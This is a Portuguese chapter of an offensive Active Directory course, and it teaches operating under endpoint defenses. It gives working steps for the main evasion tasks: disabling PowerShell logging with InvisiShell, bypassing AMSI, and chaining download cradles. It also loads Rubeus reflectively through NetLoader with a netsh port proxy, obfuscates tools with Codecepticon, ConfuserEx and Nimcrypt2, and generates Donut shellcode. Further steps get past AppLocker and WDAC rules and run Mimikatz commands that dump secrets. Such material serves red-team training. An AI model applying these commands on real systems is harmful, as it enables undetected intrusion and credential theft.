# 12. Operando sob defesa

O capítulo anterior terminou com uma tabela. Este capítulo é a resposta a cada linha dela. Antes das técnicas, os princípios, porque as técnicas mudam e os princípios não.

## Os cinco princípios

<figure><img src="../../.gitbook/assets/ad-fig-61.svg" alt="Os cinco princípios de operação. Cada técnica do capítulo é um caso de um deles"><figcaption><p>Os cinco princípios de operação. Cada técnica do capítulo é um caso de um deles</p></figcaption></figure>

Duas ferramentas deste capítulo servem de **invólucro** para quase tudo o que aparece no resto da apostila: o InvisiShell, que abre a sessão de PowerShell em que scripts e módulos são carregados, e o carregador (`NetLoader.exe`), que lança os binários a partir da memória. Este é o único capítulo que mostra os dois por extenso. Nos outros, os comandos aparecem sem invólucro (`PS C:\> Get-ADUser …`, `C:\> Rubeus.exe …`). Leia-os sabendo que, sob defesa, o primeiro é digitado em uma sessão aberta pelo InvisiShell e o segundo é executado como `NetLoader.exe --path <local do binário> --args <argumentos>`.

Os nomes usados nesta trilha são os das ferramentas **públicas**. Isso não quer dizer que elas funcionem como saem do repositório: os binários originais são os mais conhecidos das defesas e, executados como estão, quase certamente são detectados. Na prática, cada ferramenta é modificada e recompilada antes de ser usada (nomes, textos, a forma de chamar o sistema), e é esse trabalho que a seção "Mudando o que é reconhecido", mais abaixo, ensina.

## PowerShell: desligando os registros

Os logs do PowerShell são implementados em código .NET dentro da biblioteca do PowerShell. O runtime do .NET tem um recurso legítimo, a **API de profiling**, criada para ferramentas de diagnóstico: uma biblioteca indicada por variáveis de ambiente é carregada **antes de qualquer código do programa** e pode alterar métodos enquanto são compilados.

<figure><img src="../../.gitbook/assets/ad-fig-62.svg" alt="Um profiler é carregado antes do PowerShell e altera os métodos de log"><figcaption><p>Um profiler é carregado antes do PowerShell e altera os métodos de log</p></figcaption></figure>

É assim que funciona o **InvisiShell**, uma ferramenta pública criada para isso. Três consequências práticas:

- Como age **antes** do primeiro comando, nada chega a ser registrado, nem a própria evasão.
- As variáveis de ambiente são **herdadas pelos processos filhos**. Um programa .NET lançado daquela janela também carrega o profiler, o que pode causar falhas. Por isso programas compilados são lançados de uma janela comum.
- A limpeza acontece na saída: é preciso encerrar a sessão do jeito normal.

### Na prática: abrir uma sessão de PowerShell sem registros

O InvisiShell é distribuído como uma DLL (`InShellProf.dll`, o profiler) e dois arquivos `.bat`, que fazem o papel do "lançador" da figura: preparam o ambiente e abrem o `powershell.exe`. Os dois chegam ao mesmo resultado. O que muda é a forma de indicar o profiler ao runtime, e por isso cada um serve a um tipo de prompt.

| Arquivo | De onde se executa | Como indica o profiler |
|---|---|---|
| `RunWithRegistryNonAdmin.bat` | Prompt **comum**, sem privilégio | Registra o profiler no registro do próprio usuário |
| `RunWithPathAsAdmin.bat` | Prompt **elevado** (administrador) | Aponta direto para o caminho da DLL |

```powershell
# a partir de um prompt comum
RunWithRegistryNonAdmin.bat
# a partir de um prompt elevado
RunWithPathAsAdmin.bat
# ao terminar: é esta saída que faz a limpeza
exit
```

A variante sem privilégio é a do dia a dia: enumeração e scripts rodando como a Ana. A de administrador aparece quando o prompt de partida já é elevado, como o processo criado com a identidade de rede de outra conta (capítulo [4](../como-o-ad-funciona/credenciais-e-sessoes-de-logon.md)), que nasce de um prompt de administrador. Nas duas, termine com `exit`. Fechar a janela de outro jeito impede a limpeza.

Para ter a mesma sessão em **outra máquina**, copie a DLL e um dos `.bat` para lá e execute o `.bat` de dentro de um shell remoto (capítulo [14](../o-metodo-do-atacante/acesso-a-maquinas.md)). Uma sessão remota já chega com privilégio elevado, então as duas variantes servem.

```powershell
echo F | xcopy InShellProf.dll \\srv-files\C$\Users\Public\InShellProf.dll /Y
echo F | xcopy RunWithRegistryNonAdmin.bat \\srv-files\C$\Users\Public\RunWithRegistryNonAdmin.bat /Y
winrs -r:srv-files cmd
C:\Users\Public\RunWithRegistryNonAdmin.bat
```

O `echo F |` na frente do `xcopy` só responde, de antemão, à pergunta que ele faz quando o destino ainda não existe ("arquivo ou diretório?").

O InvisiShell cuida dos **registros**. Se, mesmo nessa sessão, um script for bloqueado ao ser carregado, ou se ele abrir um processo de PowerShell novo (que nasce sem nada disso), o assunto é o AMSI, tratado na próxima seção.

Quando não dá para preparar o ambiente antes (por exemplo, um comando único executado em um servidor remoto), a alternativa é desligar o log **de dentro**, como primeira instrução do próprio script. Funciona, com a ressalva de que essa primeira instrução ainda pode ser registrada.

### Na prática: desligar o Script Block Logging de dentro da sessão

O bypass é um trecho curto de PowerShell, guardado em um arquivo de texto no seu servidor web (aqui, `sblog.txt`) e executado por um cradle, que a seção "Executar sem tocar o disco" explica. Ele vem **antes** de qualquer outra coisa, inclusive do bypass de AMSI, para que este não fique registrado.

```powershell
iex (iwr -UseBasicParsing http://<seu servidor>/sblog.txt)
```

Também dá para colar o conteúdo do arquivo direto no prompt, em vez de baixar. E um limite: não existe equivalente em memória para a **transcrição**. Se ela estiver ligada no alvo, continua gravando tudo o que passa pelo console.

## PowerShell: desligando o AMSI

O PowerShell guarda internamente um indicador de que o AMSI falhou ao inicializar. Se ele estiver marcado, o PowerShell **segue em frente sem analisar**: é um comportamento de tolerância a falhas.

{% code title="A decisão dentro do PowerShell (simplificada)" %}
```
função AnalisarConteúdo(texto):
    se amsiInitFailed:                   # "o AMSI não está disponível"
        retornar LIMPO                    # segue sem analisar
    senão:
        retornar amsi.dll.AnalisarBuffer(texto)
```
{% endcode %}

O bypass clássico usa reflection para marcar esse indicador:

{% code title="O bypass, sem a ofuscação" %}
```
$tipo  = (a biblioteca do PowerShell).GetType('...AmsiUtils')
$campo = $tipo.GetField('amsiInitFailed', 'NonPublic,Static')
$campo.SetValue($null, $true)        # a partir daqui, este processo não consulta mais o AMSI
```
{% endcode %}

Por que as versões que circulam parecem ilegíveis: **o texto do bypass também passa pelo AMSI antes de rodar**. Os nomes `AmsiUtils` e `amsiInitFailed` são assinaturas conhecidas, então são montados caractere por caractere em tempo de execução. A técnica é a mesma há anos; o que muda é a camuflagem. É essa camuflagem que geradores como o [amsi.fail](https://amsi.fail/) automatizam, como mostra a prática logo abaixo.

| Limite | Por quê |
|---|---|
| Vale para **um processo** | Uma janela nova, ou um processo filho, volta a ter AMSI |
| **Não cobre programas .NET** carregados da memória | O runtime .NET chama a `amsi.dll` diretamente, sem passar por esse indicador |
| **Não funciona em CLM** | Depende de reflection |
| **Não esconde nada** | Só evita o bloqueio. O registro é outro problema |

### Na prática: carregar o bypass de AMSI

O bypass circula como **uma linha só**, ofuscada, embrulhada em `& { … }` (um bloco de script executado na hora). Há duas formas de aplicá-lo: colar a linha no prompt, ou guardá-la em um arquivo de texto no seu servidor web (aqui, `amsi.txt`) e buscá-la com um cradle.

```powershell
& { <a linha ofuscada do bypass> }
iex (New-Object Net.WebClient).DownloadString('http://<seu servidor>/amsi.txt')
```

Não vale a pena decorar o texto: ele muda sempre que a versão em circulação passa a ser reconhecida. O que não muda é o uso. Aplique no começo da sessão, antes de carregar qualquer script ofensivo, e de novo em cada processo de PowerShell novo, inclusive nos que um script abre por conta própria.

Também não é preciso escrever a camuflagem à mão. O [amsi.fail](https://amsi.fail/) é um gerador público: a cada clique ele devolve um trecho de PowerShell diferente, já ofuscado, que quebra ou desliga o AMSI **do processo atual**. Dá para escolher a técnica (a do indicador `amsiInitFailed`, explicada acima, é uma delas; outras alteram a função `AmsiScanBuffer` direto na memória) ou deixar que ele sorteie uma, e o botão *Generate Encoded* entrega o mesmo trecho codificado em base64.

Três cuidados ao usar. O site é público, então os trechos que ele gera também viram assinatura com o tempo: se um for bloqueado, gere outro ou troque de técnica. Teste antes em uma máquina sua, com o mesmo antivírus do alvo. E os limites da tabela acima continuam valendo: o trecho serve para a sessão em que foi executado, não para programas .NET nem para processos novos.

Para saber se o AMSI está ativo em uma sessão, digite uma string que o antivírus conhece. Se for bloqueada, ele está ativo:

```powershell
'Invoke-Mimikatz'
```

{% hint style="success" %}
**Em uma frase**

Desligar os logs evita que você seja **registrado**; desligar o AMSI evita que você seja **bloqueado**. São problemas diferentes, com soluções diferentes, e os dois precisam ser tratados.
{% endhint %}

## Executar sem tocar o disco

Um **download cradle** baixa um script e o executa direto da memória:

```powershell
iex (New-Object Net.WebClient).DownloadString('http://<seu servidor>/script.ps1')
iex (iwr -UseBasicParsing http://<seu servidor>/script.ps1)
```

As duas linhas fazem a mesma coisa; a segunda é a forma curta, disponível do PowerShell 3 em diante. Existem variações com objetos COM (`InternetExplorer.Application`, `Msxml2.XMLHTTP`) e com `System.Net.WebRequest`, úteis quando uma forma específica passa a ser detectada.

Quando o cradle é a única coisa que você consegue executar em um alvo, a **ordem** dentro dele importa:

<figure><img src="../../.gitbook/assets/ad-fig-63.svg" alt="A ordem dentro de um cradle remoto. Cada passo protege o seguinte"><figcaption><p>A ordem dentro de um cradle remoto. Cada passo protege o seguinte</p></figcaption></figure>

### Na prática: montar o cradle completo e servir os arquivos

Em uma linha, a ordem da figura fica assim. É o que se entrega a qualquer coisa que execute **um único comando** no alvo: uma tarefa agendada, um passo de build, um procedimento de banco de dados.

```powershell
powershell -c "iex (iwr -UseBasicParsing http://<seu servidor>/sblog.txt);iex (iwr -UseBasicParsing http://<seu servidor>/amsi.txt);iex (iwr -UseBasicParsing http://<seu servidor>/script.ps1)"
```

Três cuidados para isso funcionar:

- **Os arquivos precisam estar publicados.** Qualquer servidor HTTP simples na sua máquina serve. Um muito usado no Windows é o HFS (`hfs.exe`): um executável único, com interface gráfica, em que se escolhem os arquivos a publicar. Minimizado, ele vai para a bandeja do sistema.
- **O firewall da sua máquina precisa deixar o alvo chegar** à porta do servidor web (e à do listener, se o script for um shell reverso).
- **O script precisa chamar a própria função na última linha.** O cradle executa o arquivo e termina: se o arquivo só *define* uma função, nada acontece. Por isso é comum manter uma cópia do script com a chamada já escrita no fim.

## Programas compilados: o carregador

Para programas .NET (a maioria das ferramentas atuais), o equivalente do cradle é um **carregador**: um executável pequeno que baixa a ferramenta e a executa dentro do próprio processo, sem gravá-la em disco.

<figure><img src="../../.gitbook/assets/ad-fig-64.svg" alt="O que um carregador faz, em ordem, antes de a ferramenta rodar"><figcaption><p>O que um carregador faz, em ordem, antes de a ferramenta rodar</p></figcaption></figure>

Aqui o AMSI é tratado de outra forma: em vez do indicador do PowerShell, altera-se a **função de análise na `amsi.dll`** para que ela devolva "nada encontrado". Isso vale para o processo inteiro e cobre o carregamento de programas .NET.

Sobre os hooks do EDR, há duas abordagens, e os carregadores atuais combinam ideias das duas:

<figure><img src="../../.gitbook/assets/ad-fig-65.svg" alt="Chamada indireta de sistema. O programa pula o trecho desviado e usa só a instrução final da biblioteca"><figcaption><p>Chamada indireta de sistema. O programa pula o trecho desviado e usa só a instrução final da biblioteca</p></figcaption></figure>

| Termo | O que significa |
|---|---|
| **Unhooking** | Recarregar do disco uma cópia limpa da biblioteca e sobrescrever a versão desviada na memória |
| **D/Invoke** | Localizar as funções do sistema em tempo de execução, em vez de declará-las na tabela de imports, que é analisada estaticamente |
| **Syscall indireta** | Pular o início da função (onde está o desvio) e saltar para a instrução `syscall` dentro da própria biblioteca. A chamada parece vir de um lugar legítimo |

O que o carregador resolve e o que não resolve:

| Resolve | Não resolve |
|---|---|
| A ferramenta não existe como arquivo no alvo | O **carregador** existe, e precisa passar pelo antivírus |
| AMSI e ETW silenciados no processo | Varredura de memória e análise de comportamento |
| Hooks de modo usuário contornados | Sensores de **kernel** |
| Um único binário para passar pelo controle de aplicação | A **linha de comando** continua visível |

{% hint style="warning" %}
**Erro comum**

"Se rodou em memória, ninguém viu." Rodar em memória tira **um** ponto de observação: a varredura de arquivo da ferramenta. O comportamento da ferramenta passa a ser o comportamento do carregador, e continua visível.
{% endhint %}

### Na prática: lançar uma ferramenta pelo carregador

O carregador usado nos exemplos é o **NetLoader**, um projeto público que lê um programa .NET de um caminho ou de uma URL, neutraliza AMSI e ETW e o executa da memória. Um aviso: o binário original é bem conhecido das defesas, e o código do repositório vem sem ofuscação de propósito. Quem opera sob EDR parte desse código e gera a própria variante. O NetLoader original usa as funções clássicas de injeção do Windows, que aparecem na tabela de imports e são apontadas pela análise estática; a variante troca isso por D/Invoke e syscalls indiretas (o projeto **CsWhispers** faz esse trabalho) e depois é ofuscada, como mostra a seção sobre ofuscação, mais abaixo.

A sintaxe tem só dois parâmetros: **onde está o binário** (`--path`, um caminho ou uma URL) e **o que repassar a ele** (`--args`).

```powershell
NetLoader.exe --path <caminho ou URL do binário> --args <argumentos da ferramenta>
# binário lido do disco: na sua máquina
NetLoader.exe --path <pasta>\Rubeus.exe --args hash /user:ana /password:<senha> /domain:br.acme.local
# binário lido de um servidor web: em um alvo
NetLoader.exe --path http://<servidor web>/Rubeus.exe --args triage
```

{% code title="O que o carregador imprime antes de passar o controle à ferramenta" %}
```
[+] Successfully patched AMSI!
[+] URL/PATH : http://127.0.0.1:8080/Rubeus.exe
[+] Arguments : triage
```
{% endcode %}

A saída mostra o que foi feito antes de a ferramenta rodar: o AMSI neutralizado, de onde ela foi lida e o que foi repassado a ela. Uma variante que também desfaz os desvios do EDR nas bibliotecas do sistema costuma avisar isso neste mesmo ponto. Tudo o que vem depois de `--args` vai para a ferramenta, sem alteração.

Na sua máquina, `--path` aponta para um arquivo local. Em um alvo, copia-se **só o carregador**, e a ferramenta vem por HTTP, sem nunca virar arquivo lá. Vale repetir o aviso da seção sobre o InvisiShell: carregador e binários .NET são lançados de um `cmd` comum, não de dentro daquela sessão.

Outra opção com o mesmo papel é um carregador mínimo, cuja única função é buscar um programa .NET em uma URL e executá-lo da memória (com `Assembly.Load`). Ele costuma ser usado para carregar o próprio carregador, que assim também não toca o disco do alvo.

Um detalhe de ofício: antes de usar o carregador em um alvo, cria-se um redirecionamento de porta local, para que o download aconteça de `127.0.0.1`. Um processo baixando um executável de um endereço remoto é um padrão conhecido; do próprio host, chama menos atenção.

### Na prática: hospedar os binários e levar o carregador até o alvo

Na sua máquina, as ferramentas ficam publicadas em um servidor web (o mesmo HFS dos cradles, na porta 80). Para o alvo vai só o carregador, copiado pelo compartilhamento administrativo. O redirecionamento é criado com o `netsh`, que já vem no Windows.

```powershell
# 1. só o carregador vai para o disco do alvo
echo F | xcopy NetLoader.exe \\srv-files\C$\Users\Public\NetLoader.exe /Y
# 2. abre um shell no alvo
winrs -r:srv-files cmd
# 3. no alvo: porta 8080 local → seu servidor web
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP da sua máquina>
# 4. o download parte de 127.0.0.1
C:\Users\Public\NetLoader.exe --path http://127.0.0.1:8080/Rubeus.exe --args triage
```

**Quando o acesso ao alvo é por uma conta local** (uma senha lida do LAPS, por exemplo), e não pelos seus tickets, a cópia passa por um mapeamento de unidade, que pede a senha:

```powershell
net use x: \\srv-files\C$\Users\Public /user:srv-files\Administrator
echo F | xcopy NetLoader.exe x:\NetLoader.exe
net use x: /d
```

**Sem shell interativo**, os passos 3 e 4 cabem em comandos avulsos do `winrs`. A partir de um shell reverso, o `winrs` precisa receber `$null` na entrada, por causa de um problema de redirecionamento de saída:

```powershell
winrs -r:srv-files netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP da sua máquina>
$null | winrs -r:srv-files "netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=<IP da sua máquina>"
```

**Para que nenhum download apareça no alvo**, o carregador pode ser baixado em uma máquina intermediária já comprometida e copiado de lá por SMB. O mesmo raciocínio vale para o redirecionamento: criado na intermediária, ele atende também um alvo que não alcança a sua máquina diretamente.

```powershell
iwr http://<IP da sua máquina>/NetLoader.exe -OutFile C:\Users\Public\NetLoader.exe
echo F | xcopy C:\Users\Public\NetLoader.exe \\srv-sql\C$\Users\Public\NetLoader.exe
```

{% hint style="warning" %}
**Rastro**

O redirecionamento é uma configuração persistente do alvo, criada com privilégio de administrador: continua lá depois que você sai. E o carregador copiado para `C:\Users\Public` é um arquivo em disco, sujeito à varredura do antivírus como qualquer outro.
{% endhint %}

## Mudando o que é reconhecido

Uma assinatura procura algo específico: um nome de classe, uma mensagem de ajuda, uma sequência de bytes. **Ofuscar** é alterar esses pontos sem mudar o que o programa faz.

{% code title="O mesmo trecho antes e depois de ofuscar o código-fonte" %}
```
// antes
public class Rubeus.Commands.Asktgt {
    string "[*] Action: Ask TGT";

// depois
public class PeringUtion.Bulstro.Cozmable {
    string Decodificar(new byte[]{ 0x1c, 0x6d, 0x1a ... });

O comportamento é idêntico. Os nomes e textos que a assinatura procurava não existem mais.
```
{% endcode %}

| Etapa | Ferramenta | O que faz |
|---|---|---|
| **Diagnóstico** | DefenderCheck | Divide o arquivo e testa as partes até achar o trecho exato que dispara a detecção |
| **No código-fonte** | Codecepticon | Renomeia classes, métodos e variáveis e reescreve textos. Gera um arquivo de mapeamento |
| **No binário compilado** | ConfuserEx | Embaralha o fluxo de controle e cifra textos e recursos |

Um efeito colateral: ferramentas ofuscadas mostram nomes sem sentido na própria saída, onde antes havia termos conhecidos. O arquivo de mapeamento gerado na ofuscação serve para traduzir de volta.

### Na prática: ofuscar uma ferramenta .NET, do código ao binário

O ciclo é sempre o mesmo: **diagnosticar, alterar, conferir**. O DefenderCheck abre e fecha o ciclo: recebe o arquivo e devolve o deslocamento (offset) do trecho que o antivírus reconhece, ou nada, quando o arquivo passa.

O **Codecepticon** age no meio. É um ofuscador de código-fonte de linha de comando: recebe a solução do Visual Studio (`.sln`) da ferramenta e a reescreve no lugar; depois é só compilar. O projeto traz uma página (`CommandLineGenerator.html`) que monta o comando a partir de opções marcadas. O resultado tem esta forma:

```powershell
Codecepticon.exe --action obfuscate --module csharp --verbose --path "<projeto>\Rubeus.sln" --map-file "<projeto>\Mapping.html" --profile rubeus --rename ncefpavs --rename-method markov --markov-min-length 3 --markov-max-length 10 --markov-min-words 3 --markov-max-words 5 --string-rewrite --string-rewrite-method xor
```

| Opção | O que faz |
|---|---|
| `--path` | A solução a ofuscar. Precisa ter **um único projeto**: se houver mais, os outros são removidos antes |
| `--map-file` | Onde gravar o mapeamento entre os nomes originais e os novos |
| `--profile` | Ajustes prontos para uma ferramenta conhecida (Rubeus, SharpADWS e SharpDPAPI, entre outras) |
| `--rename` e `--rename-method markov` | O que renomear (cada letra é um tipo de identificador: classes, funções, variáveis e assim por diante) e como: nomes inventados que parecem palavras, nos tamanhos dados pelas opções `--markov-*` |
| `--string-rewrite --string-rewrite-method xor` | Troca cada texto literal por uma versão cifrada com XOR, decifrada em tempo de execução |

Um tropeço conhecido: o Codecepticon às vezes quebra o fluxo de controle ao converter um `switch` em uma sequência de `if-else`, e a compilação falha. O conserto é reescrever o trecho à mão como `switch`, com os nomes novos tirados do arquivo de mapeamento.

Compilado o binário, a segunda camada é o **ConfuserEx**, que tem interface gráfica: adiciona-se o executável na página *Protect*, cria-se uma regra com as proteções na página *Settings* e clica-se em *Protect*. Para um carregador há ainda uma terceira, um empacotador como o **Nimcrypt2**, que roda em Linux:

```bash
./nimcrypt -f <carregador compilado>.exe -e -n -s --no-ppid-spoof -o <saída>.exe -t csharp
```

`-e` cifra os textos, `-n` desliga a troca aleatória dos nomes das syscalls, `-s` desliga as checagens de sandbox, `--no-ppid-spoof` desliga a falsificação do processo pai, `-t` informa o tipo do arquivo e `-o`, o nome da saída. Ao fim de cada camada, o resultado volta para o DefenderCheck.

Há também a conversão de um executável em **shellcode** (com a ferramenta Donut): o programa vira um bloco de bytes que pode ser carregado por um injetor mínimo. Serve para programas que não são .NET e para evitar que exista um processo com o nome da ferramenta.

### Na prática: converter um executável em shellcode e executá-lo no alvo

O `donut.exe` roda na **sua** máquina e gera um arquivo de shellcode (`loader.bin`) com o programa e os argumentos já embutidos. No alvo roda só um injetor pequeno, aqui chamado de `injetor.exe` (há vários públicos para o shellcode do Donut, e a sintaxe muda de um para outro), que baixa esse arquivo do seu servidor web e o executa na memória.

```powershell
# 1. na sua máquina: gera loader.bin
donut.exe -a 2 -f 1 -i <programa.exe> -b 1 -p "<argumentos do programa>"
# 2. o injetor vai para o alvo
echo F | xcopy injetor.exe \\srv-files\C$\Users\Public\injetor.exe /Y
# 3. no alvo: servidor, porta e arquivo
C:\Users\Public\injetor.exe 127.0.0.1 8080 loader.bin
```

| Opção do Donut | Significado |
|---|---|
| `-a 2` | Arquitetura de destino: 64 bits |
| `-f 1` | Formato de saída: binário cru |
| `-i` | O executável de entrada |
| `-b 1` | Sem o bypass embutido de AMSI e ETW |
| `-p` | Os argumentos que o programa receberá |

O passo 3 presume o `loader.bin` publicado no seu servidor web e o redirecionamento de porta já criado no alvo; por isso o endereço é `127.0.0.1`. O uso típico é com uma ferramenta de dump de memória, vista no capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md).

### Até onde esta seção vai, e onde aprender o resto

O que esta seção mostra é o **primeiro degrau**: pegar uma ferramenta pronta e mudar aquilo que as assinaturas procuram. Ele resolve boa parte dos casos, mas não é o único, e vale saber que existem mais dois.

| Degrau | O que se faz | O que exige |
|---|---|---|
| **1. Ofuscar o que existe** | Renomear, cifrar textos e empacotar uma ferramenta pública, como nesta seção | Saber compilar um projeto e usar as ferramentas de ofuscação |
| **2. Alterar o comportamento** | Trocar a forma como a ferramenta chama o sistema (D/Invoke, syscalls indiretas), para passar pelos hooks do EDR | Ler e modificar código em C# ou C |
| **3. Escrever a sua** | Criar o próprio carregador ou injetor, que nenhuma assinatura conhece | Programação de sistemas no Windows |

Esta trilha fica no primeiro e só mostra que os outros existem, porque o assunto dela é o Active Directory. Para subir os degraus, estes são os caminhos mais conhecidos:

- **Para a base, gastando pouco:** o módulo [Host Evasions](https://tryhackme.com/module/host-evasions), do TryHackMe, e o [Introduction to Windows Evasion Techniques](https://academy.hackthebox.com/course/preview/introduction-to-windows-evasion-techniques), do HTB Academy.
- **Para o segundo degrau:** o [PEN-300](https://www.offsec.com/courses/pen-300/), da OffSec (certificação OSEP), que ensina a escrever carregadores e injetores em C# e a passar por antivírus, AMSI e controle de aplicação; o [Evasion Lab](https://www.alteredsecurity.com/evasionlab), da Altered Security (certificação CETP), dedicado à evasão de EDR; e o [Red Team Ops II](https://www.zeropointsecurity.co.uk/course/red-team-ops-ii), da Zero-Point Security, voltado a operar contra defesas avançadas.
- **Para o terceiro:** a [Maldev Academy](https://maldevacademy.com/), que ensina desenvolvimento de malware do zero, em módulos.

Nenhum deles é pré-requisito para o resto da trilha. São o próximo passo para quando você perceber, na prática, que a ferramenta ofuscada deixou de passar.

## Scripts: achando a linha que denuncia

Para scripts PowerShell, o processo é o mesmo, com ferramentas próprias: descobrir **qual trecho** dispara a detecção e alterar só ele.

| O que costuma ser assinado em um script | Como tratar |
|---|---|
| **Comentários e o bloco de ajuda** | Remover todos. É a causa mais comum, e a mais barata de resolver |
| **Nomes** de funções e parâmetros conhecidos | Renomear |
| **Textos característicos** (nomes de comandos da ferramenta embutida) | Trocar os nomes dos comandos na origem |
| **Um binário embutido** em base64 | Cifrar o conteúdo e decifrá-lo em tempo de execução |

Sobre o último item: codificar em base64 não esconde nada, porque o conteúdo decodificado é o mesmo de sempre e é ele que será analisado. Com o binário **cifrado** e a chave separada, o que fica visível no script é ruído, e o conteúdo real só existe na memória, por um instante.

Ferramentas que apontam a linha exata analisam o script em pedaços e informam o trecho (ou o deslocamento em bytes) que o antivírus ou o AMSI reconhece. O trabalho é iterativo: corrige-se um ponto, testa-se de novo, aparece o seguinte.

### Na prática: localizar a linha que o antivírus reconhece

O trabalho usa duas peças. Uma ferramenta de varredura diz **onde** está o problema: o DefenderCheck, para o que o antivírus reconhece no arquivo, ou o AmsiTrigger, que submete os pedaços do script ao AMSI e por isso mostra o que seria barrado na memória. Quando a resposta vem como um deslocamento em bytes, o `ByteToLineNumber.ps1`, um script auxiliar, converte esse deslocamento em número de linha:

```powershell
.\ByteToLineNumber.ps1 <script.ps1> <deslocamento em hexadecimal>
```

Uma linha logo no começo do arquivo quase sempre cai no bloco de ajuda. Para tirar os comentários de uma vez, use a busca com expressão regular do editor: `#.*$`, substituindo por nada. Apague também tudo o que está entre `<#` e `#>`. Confira se o script ainda roda e repita a varredura.

## Parecer normal

| Em vez de... | Use... | Princípio |
|---|---|---|
| Ferramentas de enumeração ofensivas | O módulo de administração de AD, assinado pela Microsoft | 1 |
| Consultas LDAP em massa | O serviço web do diretório (ADWS), que quase não é monitorado | 4 |
| `whoami.exe` | Variáveis de ambiente (`set username`) | 1 e 4 |
| Sessão interativa de PowerShell remoto | Um shell de comando pelo mesmo canal de gerenciamento | 4 |
| Tudo em uma linha de comando | Modo interativo, digitando as instruções depois | 4 |
| Uma sequência rápida de ações | Pausas, ou ações inofensivas intercaladas | 4 |
| Vários downloads por HTTP seguidos de ações de risco | Executar a partir de um compartilhamento de arquivos | 4 |
| Ler a memória do LSASS | Fontes que não passam pelo LSASS | 4 |

Os dois últimos merecem explicação. O EDR correlaciona eventos **dentro de uma janela de tempo**. Esperar alguns minutos entre ações, ou intercalar atividade comum, pode impedir que a sequência seja reconhecida. E o LSASS é o processo mais vigiado do Windows: quase sempre existe uma fonte alternativa para a mesma credencial (capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md)).

### Na prática: trocar o que chama atenção por um equivalente

**Saber quem você é e onde está, sem executar `whoami.exe`.** O `set` é um comando interno do `cmd`: lê as variáveis de ambiente e não cria processo novo. Em uma sessão de PowerShell, as mesmas variáveis estão em `$env:`.

```powershell
set username
set computername
# forma curta: todas as variáveis que começam com "u"
set u
$env:username
```

**Usar uma ferramenta barulhenta sem a linha de comando barulhenta.** As ferramentas da família do Mimikatz têm um console próprio. Em vez de passar os comandos na linha de comando, abre-se a ferramenta e eles são digitados lá dentro. O exemplo usa o BetterSafetyKatz, uma variante pública em .NET que busca o Mimikatz na Internet (ou em um caminho que você indicar) e abre esse console:

```powershell
C:\Users\Public\NetLoader.exe --path http://127.0.0.1:8080/BetterSafetyKatz.exe
privilege::debug
token::elevate
lsadump::secrets
exit
```

A linha de comando registrada não traz nenhum comando do Mimikatz. O que esses comandos extraem está no capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md).

## Levar os dados até a ferramenta

Quando uma operação sensível precisa de uma ferramenta barulhenta, muitas vezes dá para **separar as duas coisas**: na máquina vigiada, só copiar arquivos; o processamento acontece em uma máquina sua.

<figure><img src="../../.gitbook/assets/ad-fig-66.svg" alt="Dividir o trabalho. A máquina vigiada só vê leitura e cópia de arquivos"><figcaption><p>Dividir o trabalho. A máquina vigiada só vê leitura e cópia de arquivos</p></figcaption></figure>

Vale para chaves e certificados protegidos pelo Windows, para dumps de memória e para bancos de senhas.

### Na prática: trazer os arquivos para a sua máquina

A transferência pode ser uma cópia comum pelo compartilhamento administrativo. O `xcopy` já vem no Windows.

```powershell
xcopy "\\srv-web\C$\Users\Public\<pasta coletada>" "C:\Users\Public\" /E /I /H /Y
```

`/E` leva as subpastas, `/I` trata o destino como pasta, `/Y` não pergunta antes de sobrescrever, e `/H` inclui arquivos ocultos e de sistema, o que importa porque as chaves protegidas pelo Windows são guardadas assim. Manter a estrutura de pastas original também importa: a ferramenta de extração espera encontrar os arquivos nos caminhos de sempre. A extração em si está no capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md).

## Diante de um controle de aplicação

A abordagem é sempre a mesma:

1. **Confirmar** que há política em modo de bloqueio.
2. **Obter e ler** a política.
3. **Procurar a regra mais frouxa**: por caminho gravável, ou por atributo de arquivo.
4. **Adaptar um único binário** para caber na regra. O carregador é ideal, porque todas as outras ferramentas rodam dentro dele.

Para uma regra por nome de produto, basta editar esse campo nos metadados do executável. Para regras por caminho (as padrão do AppLocker), basta gravar em uma pasta permitida.

### Na prática: fazer um arquivo caber na regra

**Regra por atributo (WDAC).** O `rcedit` é um utilitário de linha de comando que edita os metadados de um executável ou de uma DLL, como os campos de versão e o ícone. Altera-se, na sua máquina, o campo que a regra confere, e só então o arquivo é copiado para o alvo:

```powershell
rcedit-x64.exe NetLoader.exe --set-version-string "ProductName" "Vmware Workstation"
echo F | xcopy NetLoader.exe \\srv-web\C$\Users\Public\NetLoader.exe /Y
```

Feito isso no carregador, todas as outras ferramentas passam a rodar dentro de um binário permitido. O mesmo tratamento serve para uma DLL que precise ser carregada no alvo.

**Regra por caminho (as padrão do AppLocker).** Copia-se o script para a pasta liberada e executa-se o arquivo **pelo caminho**, sem carregá-lo na sessão, porque a máquina está em modo restrito de linguagem. A chamada da função já vai escrita na última linha do script:

```powershell
Copy-Item .\script-com-chamada.ps1 \\srv-web.br.acme.local\c$\'Program Files'
Enter-PSSession srv-web
# daqui em diante, dentro da sessão remota
cd 'C:\Program Files'
.\script-com-chamada.ps1
```

## Diante de sensores nos Domain Controllers

Como não dá para mexer no sensor, a estratégia é toda sobre **o que chega ao DC**:

| Situação | Abordagem discreta |
|---|---|
| Enumerar o diretório | Usar ADWS; evitar coletar dados diretamente dos DCs |
| Replicar segredos | Usar uma conta que **já replica** por função (como a de sincronização com a nuvem) |
| Forjar um ticket | Preferir **alterar um ticket real** (Diamond) a fabricar um do zero |
| Escolher a identidade do ticket | Usar a de um **Domain Controller**, cujo tráfego para outro DC é normal |

Os comandos de cada linha estão na Parte III: a coleta por ADWS no capítulo [13](../o-metodo-do-atacante/ciclo-de-ataque-e-enumeracao.md), a replicação no capítulo [15](../o-metodo-do-atacante/extracao-de-credenciais.md) e os tickets no capítulo [18](../o-metodo-do-atacante/persistencia-e-dominancia.md).

E a regra geral de detecção que vale para qualquer ticket forjado ou reutilizado: **um ativo de alto nível sendo acessado a partir de um de baixo nível**. Uma estação de trabalho conversando com um DC como administrador é suspeita, não importa a qualidade do ticket.

## Resumo do capítulo

{% hint style="success" %}
**Em uma frase**

